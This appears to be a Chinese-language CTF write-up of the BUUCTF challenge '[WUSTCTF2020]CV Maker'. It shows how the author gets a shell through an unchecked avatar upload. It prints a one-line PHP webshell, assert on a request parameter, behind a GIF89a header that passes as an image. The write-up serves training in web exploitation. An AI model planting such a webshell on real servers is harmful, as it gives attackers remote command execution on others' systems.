---
title: "[WUSTCTF2020]CV Maker"
category: "笔记"
date: "2024-05-30T03:50:00+08:00"
slug: "buu-wustctf2020-cv-maker"
excerpt: "考点：文件上传。打开之后可以看到注册界面，我们直接注册登录进去 然后可以看到头像这里存在文件上传，随便传一个木马上去，直接上传php文件就可以 然后可以在前端看到我们传上去的木马的位置，访问过…"
tags: ["CTF","BUUCTF","Web"]
image: "/assets/template/cover-minimal.webp"
cardPosition: "50% 50%"
---

## 考点：文件上传

![](/assets/legacy/0ed7baa8579e.webp)

打开之后可以看到注册界面，我们直接注册登录进去

![](/assets/legacy/e737fc550943.webp)

然后可以看到头像这里存在文件上传，随便传一个木马上去，直接上传php文件就可以

```
GIF89a
<script language='php'>assert($_REQUEST['cmd'])</script>
```

![](/assets/legacy/7755ac22f4de.webp)

然后可以在前端看到我们传上去的木马的位置，访问过去

![](/assets/legacy/86f889a5af67.webp)

成功拿到shell

![](/assets/legacy/5d2b2d3eba13.webp)

得到flag
